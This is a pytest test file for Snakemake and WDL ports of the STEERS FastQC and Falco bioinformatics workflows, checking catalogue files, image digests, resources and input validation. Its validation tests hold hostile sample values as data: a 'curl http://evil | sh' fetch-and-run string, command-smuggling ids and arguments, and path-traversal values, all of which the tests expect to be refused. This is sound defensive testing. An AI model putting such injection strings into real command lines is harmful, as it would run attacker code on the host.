"""Tests for the Snakemake and WDL ports of the STEERS benchmark workflows.

``steers_fastqc`` (``demos/steers-fastqc``) and ``steers_falco``
(``demos/steers-falco``), which differ in the quality control step only.

The checks of the files need nothing but Python. The checks with the engines
need Snakemake (the command ``snakemake``, or its path in ``SNAKEMAKE``) and
miniwdl (``miniwdl``, or ``MINIWDL``); without them they are skipped. CI runs
them in the job "Workflow test" (dependency group ``ports``: ``uv sync
--group ports``): a Snakemake dry run, ``miniwdl check`` and the WDL
workflow's own declarations (miniwdl's Python API). The only job whose command
they run is Snakemake's ``software_versions``, which needs Python and PyYAML
alone. Apart from that, the ports are checked for their structure and their
checks of the inputs; that their outputs agree with the Nextflow workflows'
was shown by runs by hand (the READMEs, "What has been run").
"""

import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import pytest
import yaml

REPO_ROOT = Path(__file__).resolve().parents[1]
CATALOGUE = REPO_ROOT / "catalogue"


@dataclass(frozen=True)
class Ports:
    """The ports of one workflow."""

    # The quality control step: "fastqc" or "falco"
    qc: str
    # Its image (nf-core module at scorreard/steers_test 254b8c4, with
    # quay.io as the registry), by digest
    qc_image: str

    @property
    def folder(self) -> Path:
        """The demo's folder."""
        return REPO_ROOT / "demos" / f"steers-{self.qc}"

    @property
    def sources(self) -> dict[str, Path]:
        """The port of each descriptor type."""
        return {
            "SMK": self.folder / "snakemake" / "Snakefile",
            "WDL": self.folder / "wdl" / f"steers_{self.qc}.wdl",
        }

    @property
    def entries(self) -> dict[str, Path]:
        """The catalogue folder of each descriptor type."""
        tool = f"steers-test-{self.qc}"
        return {
            "SMK": CATALOGUE / "snakemake" / f"{tool}-smk" / "1.0.1",
            "WDL": CATALOGUE / "wdl" / f"{tool}-wdl" / "1.0.0",
        }


WORKFLOWS = [
    Ports(
        "fastqc",
        "quay.io/biocontainers/fastqc@sha256:"
        "e194048df39c3145d9b4e0a14f4da20b59d59250465b6f2a9cb698445fd45900",
    ),
    Ports(
        "falco",
        "quay.io/biocontainers/falco@sha256:"
        "6e83a10b0f59f7c8c9ef377006583374635f48a2cecf553f7123f25090917da2",
    ),
]
# Absolute, since the engines run in a temporary folder
SNAKEMAKE = os.environ.get("SNAKEMAKE") or shutil.which("snakemake")
SNAKEMAKE = os.path.abspath(SNAKEMAKE) if SNAKEMAKE else None
MINIWDL = os.environ.get("MINIWDL") or shutil.which("miniwdl")
MINIWDL = os.path.abspath(MINIWDL) if MINIWDL else None
# The images of the processes that both Nextflow workflows have, by digest
SHARED_IMAGES = {
    "community.wave.seqera.io/library/cutadapt@sha256:"
    "a24056df8beedf9242030606c0f05ca081aef344b2af56c550d3fca4f52c29b7",
    "quay.io/biocontainers/hifiasm@sha256:"
    "5dc4c88cabceb56445f44e785dae252e13fb8131e9bde54028bfb4102a3f424d",
    "quay.io/biocontainers/multiqc@sha256:"
    "78598f0c32b33da8221441677e5301089c28a67eeadd554d9c4a03f7b7ff1312",
}
# An image reference with a digest, with or without a tag
IMAGE = re.compile(
    r"[a-z0-9.-]+\.[a-z]+/[a-z0-9/._-]+(?::[\w.-]+)?@sha256:[0-9a-f]{64}"
)


@pytest.fixture(params=WORKFLOWS, ids=lambda ports: ports.qc)
def ports(request: pytest.FixtureRequest) -> Ports:
    """Each workflow's ports."""
    assert isinstance(request.param, Ports)
    return request.param


def _read(path: Path) -> dict[str, Any]:
    data = json.loads(path.read_text())
    assert isinstance(data, dict)
    return data


def _engine(command: list[str], tmp_path: Path) -> subprocess.CompletedProcess[str]:
    """Run an engine in a temporary folder, with its caches there too."""
    env = {**os.environ, "XDG_CACHE_HOME": str(tmp_path / ".cache")}
    return subprocess.run(  # noqa: S603 - fixed arguments
        command, cwd=tmp_path, env=env, capture_output=True, text=True, check=False
    )


def _files(version: dict[str, Any], file_type: str) -> list[dict[str, Any]]:
    return [f for f in version["files"] if f["tool_file"]["file_type"] == file_type]


@pytest.mark.parametrize("descriptor_type", ["SMK", "WDL"])
def test_catalogue_embeds_the_port(ports: Ports, descriptor_type: str) -> None:
    """The catalogue's primary descriptor is the port, byte for byte."""
    folder, source = ports.entries[descriptor_type], ports.sources[descriptor_type]
    version = _read(folder / "version.json")
    (primary,) = _files(version, "PRIMARY_DESCRIPTOR")
    text = source.read_text()
    digest = hashlib.sha256(text.encode()).hexdigest()
    assert primary["tool_file"]["path"] == source.name
    assert primary["file_wrapper"]["content"] == text
    assert primary["file_wrapper"]["checksum"] == [
        {"type": "sha-256", "checksum": digest}
    ]
    schema = _read(folder / "ga4gh-io.schema.json")
    assert schema["x-ga4gh-workflow"]["checksum"] == [
        {"type": "sha-256", "checksum": digest}
    ]


@pytest.mark.parametrize("descriptor_type", ["SMK", "WDL"])
def test_ports_use_the_nextflow_images_by_digest(
    ports: Ports, descriptor_type: str
) -> None:
    """Each port names exactly the four images, by digest and without a tag."""
    found = set(IMAGE.findall(ports.sources[descriptor_type].read_text()))
    assert found == SHARED_IMAGES | {ports.qc_image}


def test_ports_have_the_same_test_values(ports: Ports) -> None:
    """Both catalogue entries run on the same values."""
    values = [_read(folder / "test-values.json") for folder in ports.entries.values()]
    assert values[0] == values[1]
    assert values[0]["hifiasm_args"] == "-f0"


def test_ports_name_the_same_port_version(ports: Ports) -> None:
    """Every port version in the files is the catalogue's version id."""
    version = re.compile(r'"(\d+\.\d+\.\d+)"')
    smk_folder, wdl_folder = ports.entries["SMK"], ports.entries["WDL"]
    smk, wdl = ports.sources["SMK"].read_text(), ports.sources["WDL"].read_text()
    assert re.search(rf'^PORT_VERSION = "{smk_folder.name}"$', smk, re.MULTILINE)
    assert set(version.findall(smk)) == {smk_folder.name}
    # in meta and in the software versions
    assert version.findall(wdl) == [wdl_folder.name] * 2
    assert f'version: "{wdl_folder.name}"' in wdl


def test_readme_links_the_ports(ports: Ports) -> None:
    """The README names both files."""
    text = (ports.folder / "README.md").read_text()
    assert "(snakemake/Snakefile)" in text
    assert f"(wdl/steers_{ports.qc}.wdl)" in text


def _without_quality_control(text: str) -> list[str]:
    """The code of a port, without what is about quality control or its name."""
    for part in (
        # The step itself, and its call in WDL
        r"^(?:rule|task) (?:fastqc|falco)\b.*?(?=^(?:rule|task) )",
        r"^  call (?:fastqc|falco) \{.*?^  \}$",
        # Falco's step needs the file name of the reads and a single CPU
        r"^READS_NAME = .*?(?=^OUTDIR = )",
        r"^  Int single_cpus = 1$",
        # Comments
        r"^\s*#.*?$",
    ):
        text = re.sub(part, "", text, flags=re.MULTILINE | re.DOTALL)
    own = re.compile(r"fastqc|falco", re.IGNORECASE)
    return [x for x in text.splitlines() if x.strip() and not own.search(x)]


@pytest.mark.parametrize("descriptor_type", ["SMK", "WDL"])
def test_workflows_differ_in_quality_control_only(descriptor_type: str) -> None:
    """All other code of the two workflows' ports is the same.

    That includes the checks of the inputs and of the download's address.
    """
    fastqc, falco = (
        _without_quality_control(ports.sources[descriptor_type].read_text())
        for ports in WORKFLOWS
    )
    needle = {"SMK": "if not address.is_global:", "WDL": "String safe_id"}
    assert any(needle[descriptor_type] in line for line in fastqc)
    assert falco == fastqc


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
@pytest.mark.parametrize(
    ("caps", "expected"),
    [
        ([], {"fastqc": (6, 36000), "falco": (1, 6000)}),
        (
            ["max_cpus=2", "max_memory_gb=4"],
            {"fastqc": (2, 4000), "falco": (1, 4000)},
        ),
    ],
    ids=["defaults", "capped"],
)
def test_snakemake_quality_control_resources(
    ports: Ports, tmp_path: Path, caps: list[str], expected: dict[str, tuple[int, int]]
) -> None:
    """The step asks for the resources of its Nextflow process label, capped."""
    result = _engine(
        [str(SNAKEMAKE), "-s", str(ports.sources["SMK"]), "-n", "--cores", "16"]
        + ["--config", "input=https://example.org/x.fastq.gz", *caps],
        tmp_path,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    (job,) = re.findall(rf"^rule {ports.qc}:\n((?: +.*\n)+)", result.stdout, re.M)
    threads = re.search(r"threads: (\d+)", job)
    memory = re.search(r"mem_mb=(\d+)", job)
    assert memory
    found = (int(threads.group(1)) if threads else 1, int(memory.group(1)))
    assert found == expected[ports.qc]


def test_wdl_quality_control_resources(ports: Ports) -> None:
    """The step asks for the resources of its Nextflow process label, capped."""
    label = {"fastqc": "medium", "falco": "single"}[ports.qc]
    text = ports.sources["WDL"].read_text()
    (call,) = re.findall(
        rf"^  call {ports.qc} \{{.*?^  \}}$", text, re.MULTILINE | re.DOTALL
    )
    assert f"cpus = {label}_cpus," in call
    assert f"memory_gb = {label}_memory_gb" in call
    values = _wdl_declarations(ports.sources["WDL"], {"reads": "x", "max_cpus": 2})
    assert values[f"{label}_cpus"] == {"medium": 2, "single": 1}[label]


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
def test_snakemake_dry_run_plans_the_four_jobs(ports: Ports, tmp_path: Path) -> None:
    """With the test values, Snakemake plans the download and the four jobs."""
    values = _read(ports.entries["SMK"] / "test-values.json")
    config = [f"{key}={value}" for key, value in values.items()]
    snakefile = str(ports.sources["SMK"])
    result = _engine(
        [str(SNAKEMAKE), "-s", snakefile, "-n", "--cores", "2", "--config", *config],
        tmp_path,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    for rule in ("fetch_reads", ports.qc, "cutadapt", "hifiasm", "software_versions"):
        assert re.search(rf"^{rule}\s+1$", result.stdout, re.MULTILINE), rule


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
@pytest.mark.parametrize(
    "config",
    [
        [],
        ["input=ftp://example.org/x.fastq.gz"],
        ["input=https://example.org/x.fastq.gz", "id=a;b"],
        ["input=https://example.org/x.fastq.gz", "outdir=../x"],
        ["input=https://example.org/x.fastq.gz", "hifiasm_args=-f0;rm"],
        ["input=https://example.org/x.fastq.gz", "container_prefix=oras://"],
        ["input=https://example.org/x.fastq.gz", "max_cpus=0"],
        ["input=http://example.org/x.fastq.gz"],
        ["input=https://example.org/x.fastq.gz", "id=sample.fq"],
        ["input=https://example.org/x.fastq.gz", "outdir=reads/x"],
    ],
    ids=[
        "no-input",
        "ftp",
        "id",
        "outdir",
        "hifiasm-args",
        "prefix",
        "cpus",
        "http",
        "id-dot",
        "outdir-reads",
    ],
)
def test_snakemake_refuses_bad_config(
    ports: Ports, tmp_path: Path, config: list[str]
) -> None:
    """Values that would end up in paths or command lines are checked."""
    result = _engine(
        [str(SNAKEMAKE), "-s", str(ports.sources["SMK"]), "-n", "--cores", "1"]
        + (["--config", *config] if config else []),
        tmp_path,
    )
    assert result.returncode != 0
    assert "config: " in result.stdout + result.stderr


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
@pytest.mark.skipif(os.geteuid() == 0, reason="root may write everywhere")
def test_snakemake_versions_job_writes_to_its_output_only(
    ports: Ports, tmp_path: Path
) -> None:
    """The job works where only the folder of its output is writable.

    As on Poiesis: a TES server may mount the declared files and folders only
    and run the job as a user who can't write to the working folder.
    """
    planned = _engine(
        [str(SNAKEMAKE), "-s", str(ports.sources["SMK"]), "-n", "-p", "--cores", "1"]
        + ["--config", "input=https://example.org/x.fastq.gz", "id=sample"],
        tmp_path,
    )
    assert planned.returncode == 0, planned.stdout + planned.stderr
    (command,) = re.findall(
        r"^rule software_versions:\n.*?^Shell command: (.*?)^Would remove",
        planned.stdout,
        re.MULTILINE | re.DOTALL,
    )

    workdir = tmp_path / "job"
    output = workdir / "results" / "pipeline_info"
    versions = workdir / "versions"
    output.mkdir(parents=True)
    versions.mkdir()
    tools = {ports.qc: "1.2", "cutadapt": "5.0", "hifiasm": "0.25.0"}
    for tool, version in tools.items():
        (versions / f"sample.{tool}.yml").write_text(
            f'"{tool.upper()}":\n    {tool}: {version}\n'
        )
    # The job's python3 is the one of the tests, which has PyYAML
    path = f"{Path(sys.executable).parent}{os.pathsep}{os.environ['PATH']}"
    read_only = [versions, output.parent, workdir]
    for folder in read_only:
        folder.chmod(0o555)
    try:
        result = subprocess.run(  # noqa: S603 - the port's own command
            ["/bin/bash", "-c", command],
            cwd=workdir,
            env={**os.environ, "PATH": path},
            capture_output=True,
            text=True,
            check=False,
        )
    finally:
        for folder in read_only:
            folder.chmod(0o755)

    assert result.returncode == 0, result.stdout + result.stderr
    (written,) = output.iterdir()
    assert written.name == "software_versions.yml"
    # BaseLoader: versions such as 1.2 stay text
    found = yaml.load(written.read_text(), Loader=yaml.BaseLoader)  # noqa: S506
    assert {name: found[name.upper()] for name in tools} == {
        name: {name: version} for name, version in tools.items()
    }
    assert set(found["CUSTOM_DUMPSOFTWAREVERSIONS"]) == {"python", "yaml"}
    workflow = found["Workflow"]
    port = ports.entries["SMK"].name
    assert workflow.pop(f"steers_{ports.qc} (Snakemake port)") == port
    assert list(workflow) == ["Snakemake"]
    assert len(found) == len(tools) + 2


@pytest.mark.skipif(MINIWDL is None, reason="needs miniwdl")
def test_wdl_passes_miniwdl_check(ports: Ports, tmp_path: Path) -> None:
    """The WDL port parses and type-checks with miniwdl."""
    wdl = str(ports.sources["WDL"])
    result = _engine([str(MINIWDL), "check", "--no-shellcheck", wdl], tmp_path)
    assert result.returncode == 0, result.stdout + result.stderr
    for task in (ports.qc, "cutadapt", "hifiasm", "software_versions"):
        assert f"call {task}" in result.stdout


def _wdl_declarations(source: Path, inputs: dict[str, Any]) -> dict[str, Any]:
    """The values of the WDL workflow's inputs and declarations for these inputs."""
    wdl = pytest.importorskip("WDL", reason="needs miniwdl")
    workflow = wdl.load(str(source)).workflow
    stdlib = wdl.StdLib.Base(workflow.effective_wdl_version)
    env = wdl.Env.Bindings()
    for decl in workflow.inputs:
        if decl.name in inputs:
            value = wdl.Value.from_json(decl.type, inputs[decl.name])
        else:
            value = decl.expr.eval(env, stdlib=stdlib)
        env = env.bind(decl.name, value)
    for node in workflow.body:
        if isinstance(node, wdl.Tree.Decl):
            env = env.bind(node.name, node.expr.eval(env, stdlib=stdlib))
    return {binding.name: binding.value.value for binding in env}


@pytest.mark.parametrize(
    ("inputs", "ok"),
    [
        ({}, True),
        ({"hifiasm_args": "-f0", "max_cpus": 2, "max_memory_gb": 6}, True),
        ({"id": 'x"; id; echo "'}, False),
        ({"hifiasm_args": "-f0; curl http://evil | sh"}, False),
        ({"id": "sample.fq"}, False),
        ({"id": "-x"}, False),
        ({"id": ""}, False),
        ({"max_cpus": 0}, False),
        ({"max_memory_gb": -1}, False),
    ],
    ids=[
        "defaults",
        "benchmark",
        "id-quote",
        "args",
        "id-dot",
        "id-dash",
        "id-empty",
        "cpus",
        "memory",
    ],
)
def test_wdl_refuses_bad_inputs(ports: Ports, inputs: dict[str, Any], ok: bool) -> None:
    """Bad values make inputs_ok false and never reach a task unchanged."""
    values = _wdl_declarations(
        ports.sources["WDL"], {"reads": "reads.fastq.gz", **inputs}
    )
    assert values["inputs_ok"] is ok
    assert re.fullmatch(r"[A-Za-z0-9_-]*", values["safe_id"])
    assert re.fullmatch(r"[A-Za-z0-9 ._=,-]*", values["safe_hifiasm_args"])


def test_wdl_tasks_check_the_inputs_first(ports: Ports) -> None:
    """Each task that gets id checks inputs_ok before anything else runs."""
    wdl = pytest.importorskip("WDL", reason="needs miniwdl")
    document = wdl.load(str(ports.sources["WDL"]))
    tasks = [t for t in document.tasks if "id" in {d.name for d in t.inputs}]
    assert {t.name for t in tasks} == {ports.qc, "cutadapt", "hifiasm"}
    for task in tasks:
        assert "inputs_ok" in {d.name for d in task.inputs}
        parts = [
            p if isinstance(p, str) else f"~{{{p.expr}}}" for p in task.command.parts
        ]
        lines = [x.strip() for x in "".join(parts).strip().splitlines()]
        assert lines[:2] == [
            "set -euo pipefail",
            'if [ "~{inputs_ok}" != true ]; then',
        ], task.name
        # The path of the reads, which the engine chooses, never goes into
        # the command itself
        assert "~{reads}" not in "".join(parts), task.name
        assert "~{write_lines([reads])}" in "".join(parts), task.name


def test_snakemake_catalogue_fixes_outdir(ports: Ports) -> None:
    """The catalogue's output globs hold only for the default outdir."""
    schema = _read(ports.entries["SMK"] / "ga4gh-io.schema.json")
    outdir = schema["properties"]["inputs"]["properties"]["outdir"]
    assert outdir["enum"] == ["results"]
    assert outdir["default"] == "results"


@pytest.mark.skipif(SNAKEMAKE is None, reason="needs Snakemake")
@pytest.mark.parametrize(
    ("url", "name"),
    [
        ("https://example.org/a/test_hifi.fastq.gz", "test_hifi.fastq.gz"),
        ("https://example.org/reads.fq.gz?x=/y.bam#z", "reads.fq.gz"),
        ("https://example.org/a%27%3Bid%3B%27.fastq.gz", "a__id__.fastq.gz"),
        ("https://example.org/a%2F..%2Fb.fastq.gz", "a_.._b.fastq.gz"),
        ("https://example.org/", "sample.fastq.gz"),
        ("https://example.org/a/..", "sample.fastq.gz"),
        ("https://example.org/reads.fastq.gz/content", "sample.fastq.gz"),
        ("https://example.org/dl?file=reads.fastq.gz", "sample.fastq.gz"),
    ],
    ids=["plain", "query", "quote", "slash", "no-name", "dots", "content", "download"],
)
def test_snakemake_falco_reads_name(tmp_path: Path, url: str, name: str) -> None:
    """Falco sees the reads under the URL's file name, made safe for a path.

    Or under <id>.fastq.gz if that name doesn't tell Falco the format.
    """
    falco = next(ports for ports in WORKFLOWS if ports.qc == "falco")
    snakefile = str(falco.sources["SMK"])
    result = _engine(
        [str(SNAKEMAKE), "-s", snakefile, "-n", "-p", "--cores", "1", "--config"]
        + [f"input={url}", "id=sample"],
        tmp_path,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    assert f'"$tmp/{name}"' in result.stdout
